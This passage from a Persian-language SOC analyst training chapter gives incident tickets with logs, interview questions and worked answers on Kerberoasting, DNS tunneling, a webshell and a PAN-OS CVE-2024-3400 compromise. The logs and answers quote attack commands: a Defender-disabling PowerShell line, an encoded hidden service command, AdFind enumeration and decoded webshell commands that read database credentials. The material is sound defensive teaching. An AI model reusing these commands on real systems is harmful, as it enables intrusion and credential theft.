22:41:03Z  Sysmon 17 PipeName \postex_7d2e  Image rundll32.exe PID 5544
22:41:03Z  Sysmon 18 PipeName \postex_7d2e  Image powershell.exe PID 4108
22:43:58Z  Sysmon 11 powershell.exe PID 4108 -> C:\ProgramData\AdFind.exe
22:44:20Z  Sysmon 1  cmd.exe /C C:\ProgramData\AdFind.exe -f "(objectcategory=computer)" -csv name operatingSystem dNSHostName > C:\ProgramData\c.csv   Parent powershell.exe PID 4108
22:46:02Z  Sysmon 1  cmd.exe /C nltest /domain_trusts /all_trusts
22:47:30Z  Sysmon 1  cmd.exe /C net group "Domain Admins" /domain
23:18:40Z  Sysmon 3  powershell.exe PID 4108 -> 10.20.40.10:22 and 10.20.40.10:445 (B-BKP1)
00:40:12Z  Sysmon 1  powershell.exe -nop -c "Set-MpPreference -DisableRealtimeMonitoring $true; Add-MpPreference -ExclusionPath C:\ProgramData"  Parent powershell.exe PID 4108
00:40:13Z  Defender 5001 (real-time protection disabled) ; Defender 5007 (configuration changed: exclusion C:\ProgramData)
```

‏E4 : B-ERP1 ‏(10.20.10.30).

```text
23:52:07Z  4624  LogonType 3  TargetUserName svc-pan-ldap  IpAddress 10.20.10.20  NTLM
23:52:09Z  System 7045  ServiceName e81b0d4  ImagePath %COMSPEC% /b /c start /b /min powershell -nop -w hidden -encodedcommand JABzAD0ATgBl...
23:52:14Z  Sysmon 3  powershell.exe -> 203.0.113.166:443
```

‏E5 : حساب.

```text
Get-ADUser svc-pan-ldap -Properties MemberOf,PasswordLastSet
MemberOf        : {CN=B-ServerAdmins,OU=Groups,DC=clientb,DC=internal}
PasswordLastSet : 6/14/2022 10:02:33 AM
GPO "B-Servers-LocalAdmins" adds B-ServerAdmins to local Administrators on all servers.
```

‏E6 : تاریخچه‌ی vpn.partner در GlobalProtect log (60 روز).

```text
weekdays 06:00-14:00Z from 192.0.2.88 (maintenance contractor)   41 sessions
2027-03-04T22:11Z, 2027-03-11T21:47Z, 2027-03-19T22:30Z, 2027-03-26T21:58Z from 198.51.100.212
```

**چه چیزی تحویل بدهی**

1. ‏verdict و severity. چرا P3 غلط است؟
2. ‏attack chain با ATT&CK، و نام ابزار C2 با سطح اطمینان.
3. فهرست اقدام‌های containment به ترتیب، در 60 دقیقه‌ی اول. چه کسی تأیید می‌کند؟
4. ‏hunt سراسری : دنبال چه می‌گردی و کجا؟
5. چه سؤالی هنوز بی‌جواب است و به T-2122 می‌رود؟

---

### T-2122 : «فایروال را patch کرده‌ایم»

سطح : 5 از 5. فصل‌های مرتبط : L2-09، L2-01، L2-10.
تاریخ : شنبه 2027-03-27، ساعت 06:30Z، ادامه‌ی T-2121.

**شکایت یا alert**

سؤال مشتری بعد از جلسه‌ی صبح : «رمز vpn.partner و svc-pan-ldap از کجا لو رفت؟»
‏ADM-N می‌گوید : «این امکان ندارد از فایروال باشد. F001 را 27 فوریه patch کردیم و triage هم چیزی پیدا نکرد.»

**محیط**

‏B-FW-EDGE، ‏PAN-OS 10.2، از L2-09 : یافته‌ی F001، CVE-2024-3400، در KEV از 2024-04-12، EPSS 0.99999، اولویت P1، سررسید 2027-03-02، با forensic triage در روز اول.
اسکن L2-09 در 2027-02-24 بود.
قدیمی‌ترین log روی دیسک فایروال : 2027-02-19.

‏**evidence داده‌شده**

‏E1 : سابقه‌ی تغییر CHG-2027-015.

```text
CHG-2027-015  F001 PANOS-HOTFIX  owner ADM-N
2027-02-27 20:40Z  triage on device CLI:
   > grep pattern "failed to unmarshal session(\.\./" mp-log gpsvc.log
   (no output)
   result recorded: "no IOC found"
2027-02-27 21:10Z  hotfix installed ; reboot 21:18Z ; GlobalProtect back 21:26Z
```

‏E2 : دستور پیشنهادی در advisory سازنده (طبق منابع ثانویه؛ متن دقیق را از advisory چک کن).

```text
grep pattern "failed to unmarshal session(.\+.\/" mp-log gpsvc.log*
```

‏E3 : خروجی امروز همان دستور E2، روی همه‌ی فایل‌های چرخیده (خنثی‌شده).

```text
gpsvc.log.2:{"level":"error","time":"2027-02-20T11:02:51Z","message":"failed to unmarshal session(../../../var/appweb/sslvpndocs/global-protect/portal/images/hello_c4.txt) map , EOF"}
gpsvc.log.1:{"level":"error","time":"2027-02-25T02:14:07Z","message":"failed to unmarshal session(../../../var/appweb/sslvpndocs/global-protect/portal/images/x8f2a1.txt) map , EOF"}
gpsvc.log.1:{"level":"error","time":"2027-02-25T02:16:44Z","message":"failed to unmarshal session(../../../opt/panlogs/tmp/device_telemetry/minute/[command string removed in this chapter]) map , EOF"}
gpsvc.log.1:{"level":"error","time":"2027-02-25T02:21:33Z","message":"failed to unmarshal session(../../../opt/panlogs/tmp/device_telemetry/minute/[command string removed in this chapter]) map , EOF"}
```

رشته‌ی دستور داخل این خط‌ها حذف شده است: بخشی از payload ‏exploit است. برای تشخیص کافی است بدانی traversal و دستور در مقدار session آمده‌اند.

‏E4 : traffic و URL log روی B-FW-EDGE.

```text
2027-02-20T11:03:40Z  192.0.2.231     GET /global-protect/portal/images/hello_c4.txt  200  bytes 0
2027-02-25T02:14:01Z  198.51.100.233  POST /ssl-vpn/hipreport.esp  (cookie SESSID with path traversal)
2027-02-25T02:19:40Z  198.51.100.233  GET /global-protect/portal/images/x8f2a1.txt  200  bytes 61,882
```

‏E5 : تکه‌هایی از running config امروز (خنثی‌شده).

```text
set shared local-user-database user vpn.partner phash $1$...
set shared server-profile ldap LDAP-CLIENTB bind-dn "CN=svc-pan-ldap,OU=Service Accounts,DC=clientb,DC=internal"
set shared server-profile ldap LDAP-CLIENTB bind-password -AQ==...
size of running-config.xml on device : 61,874 bytes
master key : never changed since deployment (2022)
GlobalProtect gateway auth profile for "partners" : local-database, no MFA
```

‏E6 : راهنمای اصلاح سازنده برای CVE-2024-3400، طبق خلاصه‌ی منابع (بخش منابع) :

```text
Level 0 probe          : unsuccessful attempt                         -> hotfix
Level 1 test           : vulnerability tested, e.g. empty file created  -> hotfix
Level 2 potential exfil: device file copied to a web-reachable path    -> hotfix + private data reset
Level 3 interactive    : interactive command execution                -> hotfix + full factory reset
```

**چه چیزی تحویل بدهی**

1. چرا triage ‏27 فوریه چیزی پیدا نکرد؟
2. ‏timeline فایروال از 2027-02-20 تا امروز، و پیوندش با T-2121.
3. این دستگاه در کدام Level است؟ چه تصمیمی می‌گیری و چرا؟
4. فهرست کامل secret هایی که باید عوض شوند.
5. درس این پرونده برای مدل اولویت‌بندی L2-09 چیست؟

---

## 5. بخش مصاحبه : ticket زنده

در این بخش مصاحبه‌گر alert را شفاهی می‌گوید و می‌پرسد «قدم بعدی‌ات چیست؟».
جواب‌ها در «پاسخ‌نامه‌ی مصاحبه» آخر فصل است.
هر سؤال را بلند جواب بده و زمان بگیر. جواب خوب در 3 تا 4 دقیقه تمام می‌شود.

**مصاحبه‌ی 1 (از T-2111)** [L2]
«یکی از تحلیل‌گرها می‌گوید Shimcache نشان داده mimikatz روی یک لپ‌تاپ Windows 11 با Executed=Yes هست، با تاریخ 2022. می‌خواهد کل لپ‌تاپ را rebuild کند. قدم بعدی‌ات چیست؟»

**مصاحبه‌ی 2 (از T-2113)** [L2]
«alert ‏Kerberoasting داریم : یک 4769 با RC4 برای یک حساب سرویس. یک ticket است و حساب سرویس طبق مستند فروشنده فقط RC4 دارد. Tier 1 می‌گوید false positive است. چه کار می‌کنی؟»

**مصاحبه‌ی 3 (از T-2117)** [L3]
«‏4662 با GUID های replication از حساب MSOL_ روی DC. همه می‌دانیم MSOL_ حساب Entra Connect است. چرا باید وقت بگذارم؟ اگر بگذارم، اولین چیزی که نگاه می‌کنی چیست؟»

**مصاحبه‌ی 4 (از T-2120)** [L2]
«کاربری روی پنجره‌ی جعلی رمزش را زده. helpdesk ماشینش را reimage کرده. دو روز بعد حسابش از یک IP ناشناس روی DC لاگین می‌کند. شما SOC هستید. حالا چه کار می‌کنید و از کجا evidence می‌آورید؟»

**مصاحبه‌ی 5 (از T-2122)** [L3]
«یک فایروال با VPN که CVE آن در KEV است، سه سال patch نشده بود. هفته‌ی پیش patch شد و grep پیشنهادی سازنده چیزی نشان نداد. مدیر می‌خواهد پرونده را ببندد. نظرت چیست؟»

---

## پاسخ‌نامه‌ی ticket‌ها

قالب هر پاسخ : قدم‌های بررسی به ترتیب، verdict، علت یا attack chain با ATT&CK v20.1، containment و remediation، detection ای که باید می‌گرفت، و درس junior در برابر senior.
‏rule‌های detection در `L2-11-wazuh-rules.xml` (بازه‌ی 102000 تا 102049) و `L2-11-sigma-rules.yml` هستند.
انتخاب بازه : بازه‌ی 102000 تا 102099 خالی بود، چون L2-10 ‏rule ندارد و هر فصل L2-0N بازه‌ی 102N00 را گرفته است. L3 از 103N00 استفاده می‌کند (L3-08 روی 103800 است).

---

### پاسخ T-2111

**قدم‌های بررسی**

1. ادعا را از evidence جدا کن. ادعای Tier 1 دو بخش دارد : «اجرا شده» و «از 2022».
2. معنای timestamp ‏Shimcache را چک کن. ‏`LastModifiedTimeUTC` زمان `$SI` ‏LastModified خود فایل است، نه زمان اجرا (L2-02). فایل از داخل zip آمده و تاریخ zip را با خود آورده است. تاریخ 2022 یعنی سازنده‌ی ابزار فایل را آن موقع ساخته یا تغییر داده، نه این‌که روی WS01 اجرا شده. ‏WS01 در دسامبر 2026 ساخته شده است.
3. ستون Executed را با احتیاط بخوان. روی Windows 10 و 11 معنای این flag محل بحث است. L2-02 گفت «سرنخ، نه اثبات». E2 خودش تناقض نشان می‌دهد : دو نسخه‌ی mimikatz که هم‌زمان استخراج شده‌اند، یکی Yes و دیگری No.
4. دنبال mechanism مستقل اجرا بگرد : ‏Prefetch (روی کلاینت روشن است) ندارد. Amcache ندارد. Sysmon 1 با OriginalFileName ندارد. BAM ندارد. پنج منبع مستقل می‌گویند اجرا نشده است.
5. ترتیب زمانی را ببین : استخراج 09:13:58، شناسایی 09:14:22، قرنطینه 09:14:25. فایل 27 ثانیه روی دیسک بود.
6. ورودی Shimcache از کجا آمد؟ ‏AppCompat فایل را «دیده» است. نمایش پوشه در Explorer یا اسکن فایل می‌تواند ورودی بسازد. trigger دقیق روی 24H2 مستند نیست (بخش جزئیات نامطمئن).
7. حالا ببین چه چیزی واقعاً اجرا شد : ‏PwRecoveryKit.exe. ‏Prefetch با RunCount 1، Sysmon 1، Amcache با Publisher، و BAM. چهار mechanism مستقل.
8. رفتارش را ببین : بدون Sysmon 3، بدون child process، بدون persistence. hash را با hash منتشرشده‌ی سازنده مقایسه کن. اگر مطمئن نیستی، triage ایستا با روش L2-07 روی MAL-NET.
9. ‏context انسانی : ticket ‏HD-5470 توضیح می‌دهد چرا it.admin این بسته را گرفت.

**verdict**

ادعای «mimikatz اجرا شده» : false positive.
خود رخداد : benign true positive، از نوع نقض policy. ‏severity ‏P4.
اطمینان : بالا برای «mimikatz اجرا نشده» (پنج منبع مستقل). متوسط برای «PwRecoveryKit بی‌خطر است» تا وقتی triage ایستا انجام نشده است.

**علت**

‏it.admin یک بسته‌ی «بازیابی رمز» را از forum دانلود کرد. داخلش mimikatz هم بود. Defender آن را قرنطینه کرد. ابزار اصلی اجرا شد و کار خودش را کرد.
‏ATT&CK : هیچ technique مهاجمی رخ نداده است. اگر mimikatz اجرا می‌شد، T1003.001 بود.

‏**containment و remediation**

1. بسته را از WS01 پاک کن و hash بسته را در Wazuh و EDR برای hunt ثبت کن.
2. با مدیر IT درباره‌ی policy ابزار در helpdesk صحبت کن. دانلود ابزار از forum با حساب admin خطر واقعی است، حتی وقتی این بار بی‌خطر بوده.
3. پیشنهاد بلندمدت : ‏WDAC یا AppLocker روی ایستگاه‌ها، و فهرست ابزار مجاز helpdesk.
4. ‏rebuild لازم نیست. P1 کاملاً بی‌مورد است.

**detection**

‏rule ‏102000 : Sysmon 1 با `OriginalFileName` برابر `mimikatz.exe`. این rule روی اجرای واقعی صدا می‌دهد، حتی با تغییر نام فایل.
‏rule ‏102001 : Sysmon 11، ساخت فایل با نام ابزار شناخته‌شده در پروفایل کاربر. level پایین، فقط برای context.
‏Shimcache ابزار hunt است، نه منبع alert.

**درس**

موقعیت : یک artifact با ستون «Executed = Yes» و یک تاریخ قدیمی.
‏junior : همان ستون را حقیقت می‌گیرد و تاریخ را زمان اجرا می‌خواند.
‏senior : اول می‌پرسد این timestamp دقیقاً زمان چه چیزی است. بعد دست‌کم دو mechanism مستقل اجرا می‌خواهد.
درس : هیچ artifact تنهایی اجرا را ثابت نمی‌کند. ادعای اجرا با دو منبع مستقل نوشته می‌شود.

---

### پاسخ T-2112

**قدم‌های بررسی**

1. برای هر منبع بپرس timestamp به چه منطقه‌ی زمانی است و چه کسی آن را نمایش داده است.
2. منبع‌ها را دسته کن :

| منبع | منطقه‌ی زمانی | چرا |
|---|---|---|
| ‏E2، JSON خام Wazuh | UTC | فیلد `systemTime` پسوند `Z` دارد. `timestamp` هم `+0000` دارد |
| ‏E3، dashboard ‏Wazuh | وقت تهران | ‏dashboard زمان را به منطقه‌ی مرورگر نشان می‌دهد (تنظیم `dateFormat:tz`، پیش‌فرض Browser) |
| ‏E4، CSV ‏Event Viewer | وقت تهران | ‏Event Viewer زمان UTC ذخیره‌شده را به وقت محلی سرور نشان می‌دهد و همان را export می‌کند |
| ‏E5، 4624 از indexer | UTC | – |
| ‏E6، syslog ‏C-RTR01 | وقت تهران | ‏time zone روتر `Asia/Tehran` است و خط syslog سال و منطقه ندارد |
| ‏E7، کارت ورود | وقت تهران | – |

3. همه را با `L2-11-tz-normalize.py` به UTC ببر.
4. ‏logon ID را دنبال کن : ‏4663 در E2 ‏logon ID ‏`0x3a7f21c` دارد. 4624 با همین ID در E5 از 172.16.60.15 آمده است. این آدرس در pool ‏VPN است.
5. ‏WorkstationName را ببین : `DESKTOP-8HQ2T1`. این نام با نام‌گذاری `C-PC14` مشتری نمی‌خواند. کامپیوتر r.ghasemi هم آن روز خاموش بود.
6. ‏VPN را ببین : قبل از login موفق، 14 نام کاربری مختلف از 10:21 تا 10:28 محلی شکست خورده‌اند. این password spraying است.
7. ‏IP منبع VPN ‏(198.51.100.87) را با ISP خانگی کاربر مقایسه کن.

‏**timeline درست (UTC)**

| زمان | رخداد | evidence |
|---|---|---|
| 03:35:12 | ‏k.amini وارد دفتر می‌شود (07:05:12 محلی) | E7 |
| 06:51:02 تا 06:58:40 | ‏spray روی VPN، 14 نام کاربری، همه ناموفق | E6 |
| 07:07:58 | ‏IPsec phase 1 از 198.51.100.87 | E6 |
| 07:08:05 | ‏r.ghasemi وارد VPN می‌شود، آدرس 172.16.60.15 | E6 |
| 07:09:31 | ‏4624 روی C-FS01 از 172.16.60.15، ‏DESKTOP-8HQ2T1 | E5 |
| 07:12:40 تا 07:19:55 | حذف 1,243 فایل با همان logon ID | ‏E2، E3، E4 |
| 07:21:12 | ‏logout از VPN (10:51:12 محلی) | E6 |

**verdict**

‏true positive. حمله‌ی بیرونی، نه کار همکار.
‏severity ‏P2 : یک حساب، یک سرور، داده‌ی مالی حذف شد ولی از backup برگشت. اگر نشانه‌ی خروج داده پیدا شد، به P1 برو.
اطمینان : بالا برای «از راه VPN آمده» (logon ID، IP، نام workstation و ترتیب زمانی با هم می‌خوانند). متوسط برای «r.ghasemi خودش دخالتی نداشته» تا وقتی ISP خانگی‌اش چک شود.

**attack chain**

‏T1110.003 password spraying روی VPN ‏L2TP/IPsec.
‏T1133 و T1078.002 ورود با حساب معتبر.
‏T1485 حذف داده روی share.
سؤال باز : آیا قبل از حذف فایل‌ها کپی هم شدند؟ (TA0010). ‏4663 با ReadData را در همان logon ID چک کن.

‏**containment و remediation**

1. پیش‌نویس گزارش را متوقف کن. پیشنهاد HR درباره‌ی k.amini را همین حالا پس بگیر.
2. رمز r.ghasemi را عوض کن و session های VPN را ببند.
3. ‏198.51.100.87 را روی C-RTR01 مسدود کن. ولی spray از IP های دیگر هم می‌آید.
4. ‏MFA برای VPN. اگر روی MikroTik ممکن نیست، VPN را پشت RADIUS با MFA ببر.
5. ‏lockout و rate limit برای VPN، و rule برای spray روی log‌های C-RTR01.
6. حساب‌های دیگری که در spray امتحان شدند را چک کن : آیا هیچ‌کدام بعداً موفق شدند؟

**detection**

‏rule ‏102005 : 4624 نوع 3 روی سرور فایل از pool ‏VPN با نام workstation ای که الگوی نام‌گذاری شرکت نیست.
‏Sigma : «burst حذف فایل از یک حساب در 5 دقیقه» در `L2-11-sigma-rules.yml`.
تنظیم : در dashboard ‏Wazuh، ‏`dateFormat:tz` را روی UTC بگذار. یا دست‌کم در هر گزارش بنویس هر زمان از کدام نما آمده است.

**درس**

موقعیت : timeline با سه منطقه‌ی زمانی و نتیجه‌ای که یک همکار بی‌گناه را متهم می‌کند.
‏junior : اعداد را همان‌طور که روی صفحه دیده کنار هم می‌گذارد و اختلاف ساعت را «خطای ساعت سرور» فرض می‌کند.
‏senior : قبل از هر نتیجه‌گیری، منطقه‌ی زمانی هر منبع را می‌نویسد و همه را به UTC می‌برد. اختلاف دقیق 3:30 یعنی منطقه‌ی زمانی، نه ساعت خراب.
درس : اختلافی که دقیقاً برابر offset منطقه‌ی زمانی است، یک باگ نمایش است، نه evidence.

---

### پاسخ T-2113

**قدم‌های بررسی**

1. ‏0x17 را در context حساب بخوان. ‏`msDS-SupportedEncryptionTypes` برابر 4 است، یعنی فقط RC4. پس هر ticket برای این حساب، چه قانونی و چه حمله، RC4 است. ‏0x17 این‌جا تمایزی نمی‌سازد.
2. سؤال درست : «آیا درخواست‌کننده بعد از گرفتن ticket واقعاً به سرویس وصل شد؟» در E3 و E4 هر 4769 قانونی m.ahmadi یک ثانیه بعد یک اتصال به 10.10.10.30:443 دارد. درخواست s.rahimi هیچ اتصالی ندارد. ticket ای که استفاده نشود، ticket ای است که برای crack کردن گرفته شده.
3. ‏baseline : s.rahimi هرگز قبلاً برای svc-report ticket نگرفته است.
4. روی WS02 برو و process را پیدا کن. Sysmon 3 کمکی نمی‌کند، چون ترافیک Kerberos را LSASS می‌فرستد. PowerShell 4104 جواب می‌دهد.
5. ‏E6 زنجیره را کامل می‌کند : جست‌وجوی LDAP برای حساب‌هایی که SPN دارند و RC4 را می‌پذیرند، بعد `KerberosRequestorSecurityToken`، بعد base64 و POST به 10.10.99.5.
6. ‏E5 ورود اولیه را نشان می‌دهد : فایل JavaScript از داخل zip، با wscript.
7. ‏E7 : ‏ticket از شبکه خارج شده است (2418 بایت). از این لحظه crack کردن offline است و تو هیچ telemetry ای از آن نداری.

**verdict**

‏true positive : ‏Kerberoasting هدفمند.
‏severity ‏P2 : یک host و یک کاربر، به‌علاوه‌ی یک حساب سرویس در خطر. اگر svc-report امتیاز بالاتری داشت، P1.
اطمینان : بالا.

**attack chain**

‏T1566 و T1204.002 : کاربر فایل `Payroll_March_2027.js` را از zip باز کرد.
‏T1059.007 : اجرای JavaScript با wscript.
‏T1059.001 : PowerShell با `-ep bypass`.
‏T1087.002 : جست‌وجوی LDAP برای حساب‌های دارای SPN.
‏T1558.003 : ‏Kerberoasting.
‏T1041 : خروج ticket روی کانال HTTP مهاجم.
مرحله‌ی بعدی مهاجم : ‏T1110.002 (crack کردن offline).

**چرا honeytoken صدا نداد**

‏filter ‏LDAP مهاجم فقط حساب‌هایی را برگرداند که bit ‏RC4 ‏(0x4) در `msDS-SupportedEncryptionTypes` دارند.
اگر honeytoken ‏`svc-backup-old` آن bit را ندارد یا فقط AES دارد، از فهرست مهاجم بیرون می‌ماند. ابزارهای عمومی Kerberoasting هم گزینه‌ای دارند که فقط حساب‌های RC4 را هدف بگیرند. این را از مستند ابزار چک کن.
‏honeytoken باید «خوشمزه» باشد : ‏RC4 مجاز، نام شبیه admin یا سرویس قدیمی، `PasswordLastSet` قدیمی.

‏**containment و remediation (ساعت اول)**

1. رمز svc-report را همین حالا با یک مقدار تصادفی 30+ کاراکتری عوض کن. این کار مسابقه با crack کردن offline است. هر دقیقه مهم است.
2. ‏WS02 را ایزوله کن (MikroTik، مثل PB-01 در L2-01) و حافظه بگیر.
3. رمز s.rahimi را عوض کن و session هایش را ببند.
4. ‏4624 و 4768 برای svc-report را از 13:47 به بعد پایش کن. هر logon از منبعی غیر از SRV-LNX01 یعنی crack موفق بوده است.
5. اصلاح بلندمدت : از فروشنده‌ی اپ AES بخواه، یا حساب را به gMSA ببر. مقدار `msDS-SupportedEncryptionTypes` را 0x18 بگذار و بعد از آن رمز را دوباره reset کن تا کلید AES ساخته شود.

**جواب به پیشنهاد استثنا**

رد می‌شود.
استثنای کامل یعنی هر Kerberoasting آینده روی همین حساب ساکت است.
به‌جایش استثنا را محدود کن : ‏RC4 برای svc-report فقط از hostهایی که واقعاً کلاینت اپ‌اند عادی است. ‏rule ‏102010 همین را پیاده می‌کند.

**detection**

‏rule ‏102010 : فرزند 100300. ‏SPN در فهرست استثنای RC4 هست، ولی درخواست از hostی است که در فهرست کلاینت‌های اپ نیست. level 13.
‏Sigma : ‏4104 با `KerberosRequestorSecurityToken` یا filter ‏LDAP روی `msDS-SupportedEncryptionTypes`.
‏hunt : ‏4769 ای که در 60 ثانیه‌ی بعد هیچ اتصالی از همان IP به میزبان سرویس ندارد (correlation بین DC و Zeek).

**درس**

موقعیت : حسابی که به‌خاطر فروشنده فقط RC4 دارد.
‏junior : چون RC4 برای این حساب «عادی» است، کل alert را عادی می‌گیرد و می‌خواهد حساب را از rule بیرون بگذارد.
‏senior : وقتی یک شاخص (etype) در یک context تمایز نمی‌سازد، شاخص دیگری پیدا می‌کند : آیا ticket استفاده شد؟ از کدام process آمد؟
درس : استثنا برای یک شاخص است، نه برای یک حساب. استثنای کلی یعنی نقطه‌ی کور دائمی.

---

### پاسخ T-2114

**قدم‌های بررسی**

1. نقش DC01 را به یاد بیاور : تنها resolver داخلی است. هر query که کلاینت برای دامنه‌ی بیرونی بفرستد، DC01 آن را به name server مسئول آن دامنه می‌فرستد. پس «DC01 با NS بیرونی حرف می‌زند» رفتار عادی resolver است.
2. چون SPAN هر دو leg را می‌بیند، در Zeek ‏query داخلی را پیدا کن. ‏E2 نشان می‌دهد هر query از 10.10.10.21 سه میلی‌ثانیه بعد از DC01 به 10.10.99.5 تکرار شده است. منبع واقعی WS01 است.
3. خود داده را بسنج : ‏4,812 زیر‌دامنه‌ی یکتا برای 4,861 query، برچسب 49 کاراکتری، الفبای a-z و 2-7، نوع NULL و TXT، فاصله‌ی ثابت در burst. این امضای tunneling با کدگذاری base32 است.
4. چرا Suricata ساکت ماند : ‏SID ‏1130050 و 1130051 از L2-05 روی برچسب **hex** طولانی تنظیم شده‌اند. base32 حروف g تا z را دارد. regex ‏hex آن را نمی‌گیرد. detection روی شکل encoding بنا شده بود، نه روی رفتار.
5. ‏in-addr.arpa را کنار بگذار : PTR lookup های DC01 برای خودش و کلاینت‌ها. زیر‌دامنه‌ی زیاد دارد ولی رفتار عادی است. شاخص «تعداد زیر‌دامنه» به تنهایی کافی نیست. نوع query و دامنه‌ی ثبت‌شده هم لازم است.
6. روی WS01، Sysmon 22 چیزی ندارد. یعنی ابزار از DNS Client ویندوز استفاده نمی‌کند و خودش socket UDP باز می‌کند. Sysmon 22 فقط query هایی را می‌بیند که از API ‏DNS ویندوز رد می‌شوند.
7. ‏Sysmon 3 همین را لو می‌دهد : روی ویندوز، query های عادی را سرویس DNS Client ‏(svchost) می‌فرستد. process دیگری که مستقیم به 53/udp ‏DC وصل شود غیرعادی است.
8. حجم : حدود 154 KB بالا و 1.03 MB پایین. جهت پایین بزرگ‌تر است. یعنی احتمالاً ابزار یا دستور دریافت شده (ingress)، نه فقط خروج داده.
9. ‏persistence : ‏Run key در 02:08:46 و alert ‏102711 که 30 ساعت بی‌پاسخ ماند.

**verdict**

‏true positive : ‏DNS tunneling از WS01. ‏DC01 به خطر نیفتاده است. DC01 فقط resolver بوده است.
‏severity ‏P2.
اطمینان : بالا برای منبع و تکنیک. متوسط برای «چه داده‌ای رفت» : محتوای base32 را می‌شود decode کرد، ولی اگر رمزنگاری شده باشد، فقط حجم را می‌دانی.

**attack chain**

‏T1204.002 احتمالی برای ورود (پیدا کردن والد powershell ادامه‌ی کار است).
‏T1059.001 : ‏powershell فایل را اجرا کرد.
‏T1547.001 : ‏Run key.
‏T1071.004 : ‏C2 روی DNS.
‏T1132.001 : کدگذاری base32.
‏T1105 : دریافت داده‌ی بزرگ‌تر از ارسال.

‏**containment و remediation**

1. ‏DC01 را ایزوله نکن. ایزوله کردن تنها DC و DNS کل دامنه را از کار می‌اندازد و هیچ چیزی را مهار نمی‌کند.
2. ‏WS01 را ایزوله کن و حافظه بگیر.
3. روی DC01 یک zone محلی برای `upd-metrics.test` بساز تا query ها به NS مهاجم نرسند (sinkhole). این کار را با تغییر ثبت‌شده انجام بده.
4. روی MikroTik، ترافیک 53 از DC01 به 10.10.99.0/24 را مسدود کن.
5. ‏Run key و فایل را بعد از جمع‌آوری evidence پاک کن. حساب m.ahmadi را reset کن.
6. ‏DNS debug logging یا Analytic log روی DC01 را روشن کن تا دفعه‌ی بعد DC خودش بتواند کلاینت را نام ببرد.

**detection**

‏rule ‏102015 : Sysmon 3 با پروتکل UDP و مقصد 53 از processی غیر از svchost.exe.
‏Sigma : ‏burst ‏query برای یک دامنه‌ی ثبت‌شده با برچسب‌های طولانی، بدون فرض hex (هر الفبایی با طول بیش از 30 و تعداد زیر‌دامنه‌ی یکتای بالا در 10 دقیقه)، به‌علاوه‌ی qtype ‏NULL.
‏Suricata : ‏1130050 را با یک SID برای qtype ‏NULL و TXT به دامنه‌های غیرمجاز تکمیل کن.
فرایند : هر alert ‏level 8 مربوط به persistence باید در 24 ساعت بازبینی شود. ‏102711 این حمله را 30 ساعت زودتر نشان داده بود.

**درس**

موقعیت : ‏top talker به سمت NS مهاجم، خود DC است.
‏junior : ‏DC را به خطر افتاده فرض می‌کند و می‌خواهد ایزوله‌اش کند.
‏senior : می‌پرسد این host در این مسیر چه نقشی دارد. resolver همیشه top talker ‏DNS بیرونی است. منبع واقعی را در leg داخلی پیدا می‌کند.
درس : در DNS، آدرس منبع روی leg بیرونی معمولاً resolver است. قبل از ایزوله کردن یک سرور Tier 0، leg داخلی را ببین.

---

### پاسخ T-2115

**قدم‌های بررسی**

1. توپولوژی انتشار را بشناس : سایت فقط از B-PROXY1 منتشر می‌شود. پس در log ‏B-WEB1 همه‌ی درخواست‌ها از 10.20.30.5 می‌آیند. آدرس واقعی کلاینت فقط در log ‏B-PROXY1 هست. فرمت combined روی B-WEB1 هدر `X-Forwarded-For` را ثبت نمی‌کند.
2. پیشنهاد همکار را بسنج : مسدود کردن 10.20.30.5 روی B-FW-EDGE یعنی قطع کامل سایت شرکت، و مهاجم هم هیچ مانعی نمی‌بیند.
3. مسیر upload را از کد بخوان : ‏`$_FILES['cv']['type']` همان Content-Type ای است که مرورگر یا ابزار مهاجم فرستاده است. هیچ کنترل سمت سرور روی پسوند یا محتوا نیست. ‏`basename` نام اصلی را نگه می‌دارد.
4. پیکربندی nginx را بخوان : ‏`location ~ \.php$` روی کل سایت اعمال می‌شود، از جمله `/uploads/`. هر فایل .php در پوشه‌ی upload اجرا می‌شود.
5. فایل را بخوان : سرآیند `%PDF-1.4` برای فریب بررسی‌های سطحی، کلید `k`، و `shell_exec(base64_decode(...))`.
6. دستورها را decode کن : ‏`aWQ=` یعنی `id`. ‏`dW5hbWUgLWE=` یعنی `uname -a`. ‏`Y2F0IC4uLy4uL2NvbmZpZy9kYi5waHA=` یعنی `cat ../../config/db.php`. اندازه‌ی پاسخ‌ها (54، 112، 618 بایت) با خروجی این دستورها می‌خواند.
7. درخواست آخر با 504 تمام شد و هم‌زمان B-FW-EDGE اتصال B-WEB1 به 198.51.100.144:4444 را deny کرد. یعنی تلاش برای reverse shell و شکستش به‌خاطر egress filtering در DMZ.
8. بدون auditd، اجرای process روی B-WEB1 ثبت نشده است. ادعای «فقط همین چهار دستور» را با احتیاط بنویس : شاهدت access log و اندازه‌ی پاسخ است، نه telemetry ‏process.
9. ‏hunt : ‏YARA از L2-04 فقط همین یک فایل را گرفت. ‏find با -newer هم همین را گفت. هیچ child process، cron یا اتصال باقی نمانده است.

**verdict**

‏true positive : ‏webshell از طریق فرم upload بدون کنترل سمت سرور.
‏severity ‏P2 : یک host در DMZ، اجرای دستور با کاربر www-data، دسترسی به credential پایگاه داده. اگر نشانه‌ی خواندن جدول‌های شخصی پیدا شود، به P1 برو و موضوع اطلاع‌رسانی را باز کن.
اطمینان : بالا برای ورود و webshell. متوسط برای «فقط چهار دستور اجرا شد».

**attack chain**

‏T1190 : سوءاستفاده از فرم upload در اپ عمومی.
‏T1505.003 : ‏web shell.
‏T1059.004 : اجرای دستور با shell.
‏T1033 و T1082 : ‏`id` و `uname -a`.
‏T1552.001 : خواندن credential از `db.php`.
تلاش ناموفق برای C2 : اتصال خروجی به 4444 مسدود شد.

**داده و تعهد**

پوشه‌ی upload، ‏214 رزومه با داده‌ی شخصی متقاضیان دارد. پایگاه داده نام، ایمیل و تلفن بازدیدکنندگان را دارد.
مهاجم با webshell به همه‌ی این فایل‌ها و با credential به پایگاه داده دسترسی داشت.
اثبات خواندن نداری، ولی امکانش را داشت.
این را صریح به مشتری بگو. تصمیم درباره‌ی اطلاع‌رسانی با مشتری و مشاور حقوقی‌اش است، نه با تو.
نکته‌ی محرمانگی : رزومه‌ها را به پرونده کپی نکن. فقط فهرست نام فایل‌ها و hash بس است.

‏**containment و eradication**

1. ‏198.51.100.144 را روی B-PROXY1 یا B-FW-EDGE مسدود کن، نه 10.20.30.5.
2. قبل از حذف، فایل webshell، access log هر دو سرور و `db.php` را با hash جمع کن (L2-01).
3. اجرای PHP را در `/uploads/` قطع کن : یک `location ^~ /uploads/` بدون fastcgi، قبل از بلوک php.
